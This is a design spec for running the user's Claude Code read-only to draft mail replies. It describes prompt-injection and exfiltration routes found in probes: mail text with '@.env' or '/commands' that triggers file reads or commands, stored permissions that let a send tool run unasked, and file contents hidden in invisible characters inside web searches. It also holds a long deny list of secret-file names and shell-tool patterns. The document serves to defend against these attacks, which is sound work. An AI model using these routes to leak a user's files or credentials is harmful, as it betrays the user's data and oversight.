# Deep runs: the trial (deep reply drafts in the user's own Claude Code)

**Status:** approved by the owner, 6 December 2026: "Approve the plan" with his own button in the
0.3 coordinator's session, and "Approve the spec" with his own button in the spec's session, each
after reading the terms sentence of section 12, which he acknowledged. He asked for the strongest process: "a very
important feature that we will be using in a lot of places". Two rounds of architect and critic
passes in clean contexts and the General Coordinator's build-path check (section 14).
**Refreshed on 22 December 2026** against that day's master and Claude Code 2.1.352 (section 0). What he
decided is unchanged; the lines tagged **[22 Dec]** are new or changed. **He approved the refresh the same day**
("adelante", in the coordinator's session, to O-1 and O-2 asked together with their two risks; section 12,
"Questions of 22 December"), and O-6 and O-10 on 23 December. O-11 he answered on 24 December and approved how it is done (section 12); O-3, O-4, O-7, O-8 and O-12 are defaults he can
still veto. The slices are in
[tasks.md](tasks.md); the trial day waits for his word.

**Where it stands (23 December 2026; the pause is over).** Written: slices 1 (the
policy), 2 (the Claude Code adapter) and 4 (the runner and the contract check), each on a local branch on top of the
one before (`feat/507-deep-run-policy`, `-adapter`, `-runner`), with no pull request yet; 0.3.4, which they waited for, came out on 23 December. Slice 3 is PR #1258.
Two security reviews and the verifier went through 1, 2 and 4, with fakes only. **The contract check has now run on the real Claude Code,
2.1.352, on the owner's yes: all 38 rows hold, twice, on slice 6's code** (AC-58, AC-67; section 8, "The contract check on the real program"). **Not done:** the full mutation
run, on the pull request. **Written too: slices 5** (a deep draft in the app, every ask refused) **and 6** (its other endings), on
local branches on top of slice 3's (`feat/507-deep-draft`, `feat/507-deep-endings`), reviewed. **Then slices 7** (the question card, `feat/507-question-card`)
**and the half of 8 that needs no login** (seven invented mails, `feat/507-red-team`). No end-to-end or live check of 5 to 8 has run on a hosted Mac yet. In slice 8's other half, count the harmless searches refused because of one long word beside a row of marks.
**Small things left in the code, none lets a secret out:** patterns such as `routes/$*.tsx`, and a switch written as text (`"-i": "true"`), are refused for nothing; the property test meets a link inside a pattern only
with many more cases than its usual 4,000 (a unit test covers it); contract rows for a pattern that is only a link's name.
**A limit of section 6 to remember:** the copy check compares 20 characters at a time, so shorter pieces read with different tools can be put together.

**Issue:** [#507](https://github.com/AndresHG/hyperme/issues/507). **Size:** L by process (the
owner's request): an outside agent with the user's folders, a card that answers it, and more than
one pull request. **Version:** 0.4 (moved there on 8 December 2026), behind a switch of its own.
**Traces to:** `CLAUDE.md`, "Deep runs" (owner, 2 December 2026); research
[`2026-12-02-deep-drafts.md`](../../docs/research/2026-12-02-deep-drafts.md), decisions DD-1 to
DD-7. **Builds on:** spec 381 (the Draft card, R-17 to R-19, R-25), spec 166 (approval cards),
issue #390 (`plan_only` tools), issue #561 (the card while dictating).

## 0. What the check of 22 December 2026 changed

Everything below was read or run that day: this repository at `4e7bfff`, the installed Claude Code
2.1.352, and the official pages (section 5). **P-n** are the probes of section 8, run with the real
program against a stand-in model on this Mac: no login, no spend, invented content.

**The read-only rules hold, but not as this spec had them.** Four things were wrong:

1. **Some fetches would have left without HyperMe seeing them.** Claude Code fetches a built-in set of
   documentation sites without asking. In P-1 a fetch of `docs.python.org` with a word from the fixture
   in its address went out, unasked. R-14a relied on asks alone.
2. **The agent would have had none of the user's MCP tools.** `--restricted` loads no user settings, and
   no MCP server started in P-1. The spec, and decision DD-3, said they would.
3. **The agent could not have asked a question.** AskUserQuestion must be named in `--tools`.
4. **A mail could have made Claude Code read files by itself.** Claude Code expands `@path` in a message
   before the model sees it. In P-7 a mail holding `@README.md` put that file in the request with no tool
   call, so nothing HyperMe watches saw it, and without the deny list `@.env` did the same. A mail starting
   with `/` ran as a command. Both gates found this one. R-7a closes it.

Leaving `--restricted` out is no way round 2: in P-2 a permission stored earlier in the user's own
settings let a fake `send_mail` run **without asking**. The new command line (R-9) keeps `--restricted`,
passes the user's MCP file by path, and has HyperMe decide **every** call before it runs (R-13a).

| Requirement | On 22 December 2026 | Now |
| --- | --- | --- |
| R-1, AC-2 | **Wrong.** `[preview]` is retired: its keys are read and ignored (`crates/hyperme-core/src/config/sections.rs:220`), and 0.3 is the default | A section of its own, `[deep_runs]`; AC-2 withdrawn |
| R-4 | Holds. ⌘↵ is free on the Draft panel outside its Edit form (`app/src-tauri/src/pill.rs`, `CardAnswer::CommandSecond`). The Draft is now a panel, `DraftPanel.svelte` (spec 577), and mail rows are also in the native quick panel (spec 1049) | The Draft panel only, in the trial (R-4) |
| R-4, #625 | **Open.** Nothing said which project the start card shows when the config has several | R-4a |
| R-6 | Holds, and the app already allows one Draft at a time (`DraftWrites`, `app/src-tauri/src/mail_draft.rs:246`) | R-45 joins the two |
| R-7 | **A hole**, 4 above | R-7a |
| R-7, R-8 | Otherwise hold. `mail::wrap` (`crates/hyperme-core/src/mail.rs:130`); the read half is inside `draft::prepare` and `read_and_write` (`mail/draft.rs`, about 1147 to 1227) | Extraction is slice 3 |
| R-9 | **Wrong** in three places, above | New line |
| R-12 | **Does not work as written.** Claude Code went from 2.1.332 to 2.1.355 in 16 days, so a range tested by hand is out of date within a day or two | The contract check (R-12) |
| R-13, R-14 | `decide` holds. `--allowedTools` is not needed once every call is decided | Dropped from the line: nothing is allowed ahead of time |
| R-14a | **Not enforceable by asks alone**, above | R-13a, R-14b |
| R-15 | Holds: wildcards in the server part work, and a matching tool is removed from the agent's sight (P-4). But R-16's verbs, read as plain text, also hit the presets' own reads (`list_labels`, `get_draft`, `list_issue_types`). `ToolLists` is at `crates/hyperme-core/src/registry.rs:66`, `glob` at `:104`, `plan_only` at `:497` | An order of rules (R-16, R-17a) |
| R-17 | Links are refused by Claude Code too (P-1, P-4) | Unchanged, two layers |
| R-21 | Holds, tested end to end (P-3, P-4) | Every call also passes the hook |
| R-26, R-27 | #561 is closed: its card, `KEY_HOLDER` (`runtime.rs:3665`) and the edit form exist. The key tap has no letter key (`CardKey`, `crates/hyperme-platform/src/card_keys/mod.rs`), and picks go to 3 | The card takes the keyboard after a click, as the Edit form does (R-27a), slice 7 |
| R-30 | Holds: `OpenCards` and `within` (`crates/hyperme-core/src/approval.rs:317`, `:369`) | Same rule, counted by the run itself (slice 2) |
| R-32, R-33 | Since #654 a quick draft may answer "this mail needs no reply" | R-44 |
| R-36 | `objc2-io-kit` is in the tree with its `pwr_mgt` feature on already (`crates/hyperme-platform/Cargo.toml`) | No new feature |
| Section 7, "a stream line that cannot be parsed stops the run" | **Too strict as read:** Claude Code now sends line types it adds between versions | R-21a |
| New since: drafts turned off while one is written (#639) | A run must stop too | R-46 |

## 1. Problem and goal

A quick draft (spec 381) gets three messages and no tools. Some replies need a project: a user of
an invented personal project, a small open-source library, writes "the 2.3 release breaks my
build on macOS, is that known?", and a good answer needs the code, the changelog and the issue
tracker. The owner does that kind of lookup by hand in Claude Code today. A **deep run** hands the one task to the user's own,
unmodified Claude Code, on his own login, in a project he chose, with everything its setup already
has (in the trial, only what R-9a lets through), **read-only**, and brings the draft back to the Draft card, where only Enter saves it to
Gmail.

This spec is the **trial**: deep reply drafts only, Claude Code only, behind a switch of its own,
used by the owner on real mail until the decision rule (R-40) says whether 0.4 builds deep runs
as the research's slices say. It is built so that 0.4 adds to it (Codex, call summaries, Chat,
Settings) and does not rewrite it.

## 2. Words

- **Run:** one start of the agent for one task, from the start card to its end.
- **Project:** a name and its folders, written by hand in the config for the trial.
- **Ask:** a question from the agent, or a permission request for a tool call.
- **Read list / deny list:** the tools HyperMe lets the agent call without asking, and the tools
  it never lets the agent call (R-14, R-15).
- **Unknown tool:** a tool on neither list.

## 3. Requirements

### Switch and scope

- **R-1.** A switch of its own, `[deep_runs] enabled`, off by default **[22 Dec: its place; the 0.3
  switch it needed is gone]**. With it off nothing in this spec shows, runs or is spawned.
- **R-2.** Only reply drafts, only Claude Code, only the projects written in the config. No
  Settings page, no cue words, no Codex.
- **R-2a.** Only the owner's own projects and his own mail (his answer to Q-0). Never his
  employer's or a client's work data, which `CLAUDE.md` keeps out of scope. A company project of
  his may come later, on his word, never in the trial.
- **R-3.** Deep runs never go through the provider layer (spec 560, `hyperme-providers`): they
  start the user's own Claude Code binary and read what it prints. The two never meet in code.

### Starting a run

- **R-4.** ⌘↵ **Deep task** on the Draft card, and its button there **[22 Dec: the approved text also
  offered a button beside Draft on a mail item; the trial takes the first only, so the owner has seen the
  quick draft when he judges R-40, and nothing changes in the native quick panel]**, shows the **start card**: "Deep task · runs in your Claude Code · Sample · counts against your
  Claude plan · up to 10 min, or 20 if it asks you something · keeps a thread you can open" ("stops at about $1.00" on an API key, as `claude auth
  status --json` reports the sign-in kind). Enter starts the run; Esc starts nothing.
- **R-4a [22 Dec].** With one project, the start card names it. With several (at most 4 in the trial),
  it lists them with the first of the config chosen, and 1 to 4 choose another; Enter runs the one shown
  as chosen. HyperMe never guesses the project from the mail: that is #625, in 0.4.
- **R-5.** Nothing starts a run but Enter on the start card: no default, schedule, batch or
  background start (terms, R-38).
- **R-6.** One run at a time.

### What goes to the agent

- **R-7.** The task (fixed text; **[23 Dec]** in HyperMe's code, not in the config, so no file on disk can change it), the thread's last three messages, the
  user's words, the email style and the account's display name go to the agent **only through its
  standard input**, each in spec 381's random fence (R-25). Never on the command line, never in a
  file.
- **R-7a [22 Dec].** Every message HyperMe sends the agent is marked `client_composed: true`, so Claude Code
  passes the text as written: no `@file` or `@server:resource` is opened and no `/command` runs.
- **R-8.** The thread is read and the recipients, subject and thread are set by the app exactly as
  for a quick draft, through one shared function extracted from `draft::prepare`
  (`read_for_reply`).

### The command line and the read-only policy

- **R-9 [22 Dec].** The command line is fixed: `claude -p --restricted --strict-mcp-config --mcp-config
  <the files of R-9a> --input-format stream-json --output-format stream-json --verbose --json-schema
  <draft schema> --tools "Read,Grep,Glob,WebSearch,WebFetch,AskUserQuestion" --disallowedTools <R-15>
  --permission-prompt-tool stdio --settings <R-9b>`, the project's folders as the working folder and
  `--add-dir`, `--model`, `--max-budget-usd`, `--max-turns`, and `--no-session-persistence` exactly when
  `keep_thread` is false. There is **no `--allowedTools`**: no call is allowed ahead of time.
- **R-9a [22 Dec].** The user's MCP servers reach a run through `--mcp-config` with the path of Claude
  Code's own file (`~/.claude.json`), or the paths the project's `mcp_config` names. HyperMe passes the
  path and never opens the file, which may hold keys (R-38). What does **not** reach a run: connectors
  added on claude.ai, servers of a plugin or of one project (**[24 Dec]** the project's own come with slice 7b: section 12, R-61), plugins, skills, and the user's own
  `~/.claude/CLAUDE.md`. **[23 Dec]** Nor does the project's own `CLAUDE.md` by itself: `--restricted` leaves it out
  (section 8), so the task asks the agent to read it first, as any other file. Section 12, O-1.
- **R-9b [22 Dec].** The settings of the run, in `--settings`: `disableAllHooks: true` (hooks and mods the
  user installed do not run; HyperMe's own hook of R-13a still does),
  `permissions.blockReadsOutsideWorkingDirectories: true`, and `permissions.ask` for `WebFetch` and
  `WebSearch`, which takes away the documentation sites' free pass even if the hook were to fail.
- **R-10.** The agent's environment is cleared and given `HOME`, `USER`, `LANG`, `TMPDIR` and a
  fixed `PATH` of the known install folders (`~/.local/bin`, `/opt/homebrew/bin`,
  `/usr/local/bin`, `/usr/bin`, `/bin`), so the user's MCP servers started with `npx` or `uvx`
  still start, and no key or token of HyperMe's environment reaches the agent. **[22 Dec]** Two more,
  fixed: `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1` and `DISABLE_AUTOUPDATER=1`, so a run does not fetch
  switches Anthropic can flip from afar and behaves as the version that was checked. One function builds
  this environment for the app and for the contract check, which changes only the home, the address and the
  key.
- **R-11.** The binary comes from a path in the config or the known install folders, never a
  shell's `PATH`.
- **R-12 [22 Dec].** HyperMe runs only a Claude Code that has passed the **contract check**: a program of
  this repository that starts the installed `claude` in an empty home with a made-up key against a
  stand-in model on this Mac, has the model ask for each forbidden and allowed thing of section 8, drives
  it with **the same adapter and `decide` the app uses**, and writes a record only when every row passes:
  the version, the program's resolved path, size and date, and a **fingerprint of HyperMe's own side** (the
  table of `decide`, the flags, the settings, the environment, as templates without real folder paths), so a changed policy voids it with nobody
  having to remember. **[23 Dec]** Built stricter: it is a hash of the source files that hold them, so any change there voids the record: the
  policy and adapter, the presets, the runner and the check itself. The old record is removed before a check starts. A proxy of the check's own
  refuses everything but the stand-in, and says who was asked for. The record goes to the data folder the check is given; the installed app and a test
  copy have different ones. No login, no spend, under a minute. Before each run HyperMe compares the
  installed program with the record. Anything different, or no record, and the start card says "Claude Code
  2.1.360 is not checked yet" and Enter is refused. No build has a way round it. In the trial the
  coordinator runs the check; running it from the start card is for 0.4.
- **R-12a [22 Dec].** Each start is checked too, in two steps, because Claude Code sends its `init` line only
  after it has the message (seen in every probe).
  1. **Before any mail is written:** the answer to `initialize` must give the record's version, permission
     mode `default`, `hooks_applied: true` and `hook_on_failure_supported: true`. It must also name the
     kind of account the card said, a plan or a key, or the run ends as spec 507-check-it, R-3a says. Otherwise the run is
     killed: "Claude Code started in a way HyperMe does not know. Nothing was sent to it."
  2. **At `init`, before any call is answered:** no built-in tool beyond R-9's list and `StructuredOutput`,
     no plugin that is not built into Claude Code, and every MCP server with
     `source: "dynamic"`, the value a server from `--mcp-config` has (P-3, P-8). HyperMe does not open those files, so
     this is the test: any other value (`claudeai`, `plugin`, `user`, `managed`…) or none ends the run. The contract
     check also records the entry of a server that failed to start; so far only connected ones were seen.
     Otherwise the run is killed: "…HyperMe stopped it. It had already been given the mail."
- **R-13.** One pure function decides every tool call: `decide(&ToolCall, &RunPolicy) -> Allow |
  Ask | Refuse(reason)`, in `hyperme-core::deep`. `--disallowedTools` is built from the same table,
  so the command line and the run-time answers cannot differ.
- **R-13a [22 Dec].** `decide` answers **every** call before it runs, reads and web calls included,
  except a call Claude Code has already refused by the deny list, through a `PreToolUse` hook HyperMe registers in
  `initialize` for all tools, with `onFailure: "block"`
  and a 60 s limit. Every answer is explicit: `allow`, `deny` with the reason, or `ask`, which makes the
  call arrive as a permission request (R-21) and is used only for a card and for AskUserQuestion. When
  HyperMe cannot decide, it answers with a protocol **error**, which blocks; it never sends an empty or
  unknown answer, which Claude Code takes as "no opinion" and runs the read (P-5). The web calls arrive
  a second time as permission requests (R-9b). Both carry the same `tool_use_id` and count as **one** call: one
  decision, one line on screen, one ask against the cap. A permission request whose id had no decision, or
  whose input differs (compared as JSON values) from the one decided, is refused.
- **R-13b [22 Dec].** A tripwire: a result that is not an error, for a call `decide` never allowed, kills
  the run and says so. It finds a hole after one call has gone through; it cannot undo that call.
- **R-13c [22 Dec].** Claude Code's own tools have their rows in the table: **Read, Grep, Glob** are allowed
  only when the path, and any file pattern in the arguments, is inside the folders and not secret;
  **StructuredOutput** is allowed; **AskUserQuestion** always becomes a question; **WebSearch, WebFetch**
  follow R-14a and R-14b; any other built-in tool is refused.
- **R-13d [22 Dec].** HyperMe also reads every tool result in the stream, errors included. A result that shows
  content from a file with a secret name (Read's path, or a file name Grep puts before its lines; not any text that
  mentions `.env`) ends the run, since Claude Code calls its own deny on searches
  "best-effort".
- **R-14.** The **read list** (allowed by `decide`): each connector preset's read tools (`ToolLists.read`, by exact
  name), named as Claude Code names them, and nothing else (R-17b). **[22 Dec]** Claude Code's name holds the name the user gave the server, which
  HyperMe does not know (R-9a). So the project says which of his servers is which preset, by hand at B0
  (`presets = { gh = "github" }`). Without that line no preset read applies to a server.
- **R-14c [22 Dec].** An allowed MCP read is checked by what it carries, since it also leaves the program. A
  call that looks like the web (a word `fetch`, `web`, `url`, `http` or `crawl` in the server or tool name,
  or an address in its arguments) gets R-14a and R-14b in full. Any other is refused when it carries a key,
  or 20 or more characters of a file or of **another** server's output. 20 or more
  characters of the mail are refused in every allowed MCP read, but for one case, his yes of 23 December (section 12,
  O-6): a preset read on a mapped server that does not look like the web and whose arguments hold no web address.
  There the mail's own words may go, also when a file or another server's answer holds the same words; whatever
  goes past them in a file, another server's answer or anything else HyperMe gave the run (his words, the email style, typed answers) is still
  refused at 20 characters **[23 Dec]**. On an unknown tool's card the rule is R-24's: no `A`.
- **R-14d [23 Dec].** What leaves is what the user sees. A call to the web or to a server is refused unless every character is one known to show: Latin, Greek, Cyrillic, Chinese,
  Japanese and Korean letters, figures, signs and emoji. That leaves out what no one
  sees (tags, direction marks, variation selectors, fillers, private and unassigned characters) or marks piled on one letter, as written
  or percent-decoded; a review hid a file's text that way behind a
  harmless search. A web call is refused too when it has odd or repeated spaces, or more than 3,500 characters, which the card would
  not show whole. A search shows with the sites it names, which must be words in a list. The cost: a search that holds an emoji with its
  selector or a no-break space is refused, and so is one in Arabic, Hebrew, Hindi, Thai or another script written with marks; the agent
  asks again in other words. That is a default he can veto; the reply itself may be in any script. **Known limits:** a read of the user's own server is compared
  with what was read, but its spaces, switches and length are not limited, and the card shows only the tool; text reversed or in
  look-alike letters is not found, though a web call shows it. In a reply an indent, an emoji selector, or the marks of a script written with them can
  still carry a few bits each. Rare Latin (phonetic letters, joined `fi`) is refused in a search too.
- **R-15.** The **deny list**, passed on every run: `Bash`; for each folder, reads of the secret files, by name **[23 Dec: longer]**:
  - environments: `.env*`, `*.env`, `*.env.local`, `*.env.*.local`, `*.env.production`, `*.env.prod`, `*.env.staging`, `*.env.stage`, `*.env.development`, `*.env.dev`, `*.env.test`, `*.env.qa`, `.envrc`, `.dev.vars*`;
  - keys and key stores: `*.pem`, `*.key`, `*.p8`, `*.p12`, `*.pfx`, `*.pkcs12`, `*.ppk`, `*.jks`, `*.keystore`, `*.keychain`, `*.keychain-db`,
    `*.kdb`, `*.kdbx`, `*.psafe3`, `*.ovpn`; `id_rsa*`, `id_dsa*`, `id_ecdsa*`, `id_ed25519*` and anything ending in `_rsa` and the like;
  - logins kept by tools: `.git` whole (its `config`, `config.worktree` and modules may each hold a password), `.git-credentials`, `.npmrc`,
    `.yarnrc.yml`, `.netrc`, `_netrc`, `.pypirc`, `.pgpass`, `.my.cnf`, `.htpasswd`, `.s3cfg`, `.dockercfg`, `.docker/config.json`, `.kube/config`,
    `kubeconfig*`, `.config/gh/hosts.yml`, `.databrickscfg`, `.boto`, `rclone.conf`, `.mcp.json`, `.ftpconfig`, `sftp-config.json`, `.vscode/sftp.json`, `filezilla.xml`, `wp-config.php`, `.*_history`;
  - infrastructure: `*.tfvars*`, `*.tfstate*`, `.terraformrc`, `.vault-token`, `.vault_pass*`;
  - said by the name: `credentials*`, `.credentials*`, `*-credentials`, `*_credentials`, `*credentials.json`, `*credentials.yaml`, `*credentials.yml`, `*firebase-adminsdk*.json`, `secrets*`, `secret.txt`, `secret.toml`, `*secret*.json`, `*secret*.yaml`, `*secret*.yml`,
    `service-account*.json`, `service_account*.json`, `token.json`, `auth.json`, `password*.txt`.

  Most of the new ones come from [shhgit](https://github.com/eth0izzle/shhgit)'s list (MIT, 107 names), which carries on gitrob's (MIT, archived in 2022);
  gitleaks (MIT) looks at contents and names few files. **Left open on purpose,** since ordinary files have
  those names and an agent needs them: `settings.py`, `database.yml`, `.gitconfig`, shell start files, `*.log`, `*.sqlite`, `*.asc` (AsciiDoc too), `*.sql`. A project that keeps a password
  in one names it in `secret_patterns`. **This longer list is stricter than what he approved, so it is a default he can veto.** What it costs: a search
  whose pattern could match a secret's name is refused (`auth*`, `token*`, `service*`, `password*`, anything under `.git`), and so are a few
  ordinary files (`auth.json` in a folder of translations, `token.json` of a design system). The agent is told why and can narrow the search. A search
  in a tool HyperMe does not map is also refused for text such as `process.env`, for nothing. "The secret scan's patterns" is out, since those match contents, not names. Also the project's own `secret_patterns`; names are compared without case, as
  the Mac's disk does; the presets' forbidden tools, tools set to off or ask,
  and `plan_only` tools (#390: `create_draft`, `create_event`, `issue_write`, `save_issue`); the
  write-verb patterns (R-16) under user and `mcp__claude_ai_` names; and shell, terminal, browser
  and code-running tools by pattern (`*shell*`, `*terminal*`, `*exec*`, `*browser*`, `*navigate*`,
  `*playwright*`, `*puppeteer*`).
- **R-16.** A tool whose name holds a write verb is a write: send, reply, forward, draft, create,
  update, delete, trash, archive, label, move, post, comment, write, edit, set, add, remove, assign,
  close, merge, publish, upload, share, execute, run, invoke, submit, approve, invite, insert,
  upsert, save, push, deploy, sync, schedule, navigate, click, type, fill, and **[22 Dec]** mark, resolve. A name never makes a tool
  a read on its own. **[22 Dec]** "Holds" means anywhere in the tool's own name (not its server's, or a server
  called `clickup` would lose every tool), whatever the case: `sendmail`,
  `resend_email` and `unlabel_thread` are writes. It also refuses a harmless `get_address`; that shows under
  Refused, and loosening it is the owner's word. The presets' own reads are let through first (R-17a). On the
  command line every verb is denied anywhere in a name, except `label`, `draft` and `type`, denied only at its
  start, since the presets' reads hold them (`list_labels`, `get_draft`, `list_issue_types`).
- **R-17a [22 Dec].** The order, first match wins: (1) a tool on **any** preset's lists of forbidden, off, ask or
  `plan_only` tools: refused on every server, mapped or not (`mark_thread_spam`); (2) a tool written exactly in a mapped preset's `read` list, on that server: a read,
  whatever words its name holds (`list_labels`); (3) a name with a write verb or a shell, terminal, browser or
  code-running word: refused; (4) on a mapped server whose preset says `unlisted = "off"` (Linear), anything left: refused, not asked; on other
  servers that line does nothing; (5) anything else: unknown (R-17). A read then passes R-14c.
- **R-14a.** WebSearch and WebFetch are offered (`--tools`) but **not** on the read list, so each
  call reaches HyperMe as an ask, and `decide` answers it without a card: allowed when clean,
  refused (shown under Refused) when the query or address carries 20 or more characters of the
  thread, a secret-scan pattern, or 20 or more characters of a file or tool output the run has
  read. **[22 Dec]** The same goes for everything else HyperMe gave it: the user's words, the email style, the
  display name and answers typed on a card. "Read" means every tool result in the stream, errors included. A
  web call is refused while an earlier allowed call has no result yet. It is kept in memory for the run only
  (R-37); over 20 MB of it, every later web call is refused.
  **[23 Dec]** So is every web and connector call after the run opened a PDF or a picture, or got anything else that is not
  words: what those say cannot be compared here, and a PDF's pages may reach the agent without a line in the stream.
  Words that stand beside a result count as read. Texts are compared twice **[23 Dec]**, without case or percent-encoding, and either match refuses: as written, but for
  spaces, and by letters and digits alone, since any mark may stand between words in an address (`the-first-words`). The second by
  itself would let a password made mostly of signs out. Where 20 characters hold fewer than 10 letters or digits, as in a table of figures, the
  stretch grows until it holds 10. What one tool answered in several calls is one text, so a file read a few lines at a time is too. The key patterns are a short list in the core (private-key blocks, the common token
  prefixes, long random strings). The earlier fallback ("if web calls cannot be seen, web stays allowed") is
  **withdrawn**: fetches and searches are both seen (P-4, P-8), and a version where they are not fails R-12.
  **[23 Dec]** A WebFetch may open a link that a WebSearch or WebFetch of this run returned (O-10): the address must be
  that link whole, with nothing added or cut but a `#part`, which never reaches the site (a closing bracket ends a link and an
  opening one or a comma starts one, as in Markdown, even where the web's text goes on), and what those two tools returned is then not counted as read text.
  A WebFetch's question about the page (`prompt`) is not compared: it goes to Claude, which has the mail already, and not to the site.
  Everything else stays: the thread, the user's words, files, every MCP result, the keys and R-14b. A search still may not
  carry a page's text, and a fetching tool of an MCP server gets none of this.
- **R-14b [22 Dec].** A web call is also refused when it holds an email address or a phone number of the
  thread, at any length, and a fetch when its address is not `https`, names a user or a port, or points at
  this Mac or a private network (`localhost`, `.local`, a bare name, a private or link-local address): a
  fetch there could reach a program that acts on it.
- **R-17.** Anything the read list does not allow and the deny list does not refuse is an **unknown
  tool**. Its call becomes an ask (R-21 to R-31), unless `decide` refuses it: a tool that did not declare itself read-only (R-70), a name of R-16, an
  argument holding a secret-file path or a path outside the project's folders (symbolic links
  resolved first, so a link inside a folder that points outside it or at a secret file counts as
  outside or secret; `decide` is given the resolved paths and touches no disk itself; **[23 Dec]** see below), or a call while the ask cap (R-29) is reached.
  **[23 Dec] One decision, on the real place.** Reviews found four times a spelling that no rule looked at, so it was
  allowed. Now every path of a call goes to the same comparison with the project's folders and the secret names, and none is
  left out for how it is written. In the agent's own file tools a path that two programs may read in two ways is refused
  (`://`, `file:`, a backslash, a `$` where it starts, percent codes, a character no one sees; in a pattern also `~` where it
  starts and `@(..)`).
- **R-17b [23 Dec, default and veto: stricter than what the owner approved, O-12]. Only three kinds of tool ever run
  unasked:** the agent's own reading tools, its two web tools, and the reads of a mapped preset, each on rules made for its
  arguments. **Any other tool that R-17 does not refuse shows its card on every call** (R-24). A project's own list of tools that "only read" was approved and
  built, and is withdrawn: such a tool takes free text, where a path has no end of spellings, and HyperMe's check is the
  only one (Claude Code's `Read(...)` denies do not reach it). Five rounds of review each found new ones, so no rule here claims that
  a text is harmless. What plainly names a secret or a place outside is still refused before the card: each text as a whole, and
  each word in it with a slash, a dot or a `~`, percent codes undone and links followed. **Another spelling reaches the card**
  (`HEAD:.env`, `$HOME/x`, a path cut over two fields), and there the user's eyes are the check.
- **R-18.** HyperMe never sends Claude Code a permission update (`updatedPermissions` or a
  suggestion it could save to its own settings): an allow is for one call only.

### Watching the run

- **R-19.** The running line shows elapsed time and the last step: tool names, never their inputs
  or outputs. Each web search query and fetched address shows as it happens. Each refusal shows as
  it happens, those Claude Code made itself included (an error result for a call `decide` never saw).
- **R-20.** Esc on the running line stops the run: a stop to its process group, a kill after 2 s,
  open asks answered as refused, the queue dropped, "Deep task stopped. Nothing was saved." **[23 Dec]** Neither Esc nor the hard limit (R-30) waits for
  a call that is being decided, and Esc during the last call still ends as stopped.

### Asks: the question card (owner, 6 December 2026)

- **R-21.** The agent's asks reach HyperMe while the run waits through `--permission-prompt-tool
  stdio` and Claude Code's control protocol on the run's own standard input and output
  (`control_request` with subtype `can_use_tool`, answered by a `control_response` with the same
  `request_id`), exactly as Anthropic's own Agent SDK does it (the owner's answer to Q-2: route
  (b); no helper process, no socket). The adapter answers by request id, `respond(request_id,
  Decision)`. A question
  (AskUserQuestion) arrives as a `can_use_tool` request for that tool and is answered with
  `allow` and the answers in `updatedInput`.
- **R-21a [22 Dec].** HyperMe reads the stream strictly where it matters and loosely where it does not: a
  line that is not JSON, or a control request it does not know, stops or is refused as section 7 says; a
  line of a type it does not know is skipped and counted. `control_cancel_request` is known: Claude Code has
  withdrawn that ask, so its card closes or leaves the queue and nothing is sent. An answer for an id that is
  not open is dropped; a repeated id is refused.
- **R-22.** Every ask gets exactly one answer: on a key, on Esc, on the timeout, when the run is
  stopped, when the queue is dropped, and when the process ends with asks open. An ask HyperMe
  cannot read (malformed, an unknown subtype, an MCP elicitation) is refused and counted, never
  left open.
- **R-23.** A **question** (AskUserQuestion: 1 to 4 questions, each with 2 to 4 options, some
  allowing several choices) shows on the card one question after another, answered together when
  the last is answered. Digits pick options (several when the question allows it), typing writes a
  free answer, Enter sends. A question with no options takes typed text only; a question with more
  than 4 options or none of the expected shape is refused as malformed (R-22).
- **R-24.** A **permission ask for an unknown tool** (the owner's answer to Q-1b: the A key) shows
  the server, the tool and its full arguments, with the lines of R-71 **[25 Dec]**. **A** allows this one call; Enter and Esc refuse it. When the arguments are longer
  than the card shows, A works only after ⌘K has shown them in full. When an argument holds 20 or
  more characters copied from the thread, the card says "This sends words from the mail" and A is
  not offered; nor is it when R-14a's check finds a key, read text **[22 Dec]**, or anything else HyperMe gave the agent: the user's words, name,
  email style and typed answers **[23 Dec]**. The guards of R-25 to R-31 hold for every such card.
- **R-25.** The card never offers to allow a call `decide` refuses: a write, a shell or code-running
  tool, a secret file, a path outside the folders. Those are refused at once and shown under
  Refused.
- **R-26.** Every card carries the header "The agent asks · Deep task · <project>" and the line
  "Asked by the agent; the mail it read may have shaped this". All its text is plain text with R-19
  marks, key-like strings and file paths marked, and no live link.
- **R-27.** Keys on the card act only while the card holds the keyboard (through #561's card), and
  only 500 ms after it appears, so a key meant for something else never answers it.
- **R-27a [22 Dec].** The card does not take keys from the app in front. An ask comes minutes into a run, while
  the user types elsewhere, and the bubble's key tap would take an `a` meant for a mail. So `A`, digits and
  typing work after **a click on the card**, which gives it the keyboard as the Edit form does; until then
  only Esc is the card's. `A` and digits also wait for 500 ms with no key pressed, so a card that takes
  another's place is not answered by typing under way. The keyboard goes back when an ask closes: **each
  permission card needs its own click**; the questions inside one ask share one.
- **R-28.** One card at a time; a second ask waits behind the first, in order.
- **R-29.** At most 5 asks reach the card per run; after that every ask is refused and the
  running line says why.
- **R-30.** The run's time limit pauses while a card is open, as spec 166's does, and a hard limit of twice
  `time_limit_min` holds whatever the cards do. **[23 Dec]** The run is a plain state machine that is told the
  time, so it counts this itself; `OpenCards` and `approval::within` need a clock and a runtime of their own.
- **R-31.** A card left 10 minutes is answered as Esc: a question unanswered, a call refused.
- **R-31a [23 Dec, slice 7: defaults he may veto].** How the card was built where R-23 to R-31 leave it open:
  - **No button allows a call.** The card has Refuse, Stop and, when there is more, Show all. Only `A`, after a click on the card, allows.
  - **The mouse works at once:** an option, Send, Refuse and Stop take a click with no click before it, after the same 500 ms.
  - **What a tool would get is shown exactly:** a character no one sees shows by its number (`\u{200b}`). Over 20,000 characters can't be
    shown, so that call can't be allowed. ⌘K starts the 500 ms again, since it shows new text.
  - **`A` also waits until the end of what the tool would get has been in view.** The card scrolls, so arguments short enough not to be cut
    could still end below its edge. Ones that fit count as read at once; for longer ones the hint says to scroll. Each ask starts at its top.
  - A digit picks only while nothing is typed; with words in the field it is a digit of the answer.
  - **A dictation started while the card has the keyboard writes into its field,** never into another app, and only the user sends it. On a
    tool's card, which has no field, its words stay on the clipboard; so do words spoken for a question that is over before they are ready. During any dictation the card takes no
    key: the dictation's Esc cancels it and never the run, and an ask that comes meanwhile shows once the dictation is over. One that
    was on screen before the dictation answers to a click afterwards, not to Esc, and its hint says so.
  - After an ask closes, the running line holds no keys, so an Esc pressed twice never ends the run; its Stop button does.
  - The running card then says that a question was answered, not with what. The result lists what he allowed under "You allowed", apart from Refused.
  - Words typed and not sent are lost when another card takes the question's place; the question itself comes back.

### The result

- **R-32.** The agent's final object is checked against the draft schema (`jsonschema`), then the
  body as a quick draft is checked (`draft::checked`: plain text, under 4,000 characters, not empty).
  A valid result lands in the Draft card with the header "Deep task · <project>" and, under ⌘K,
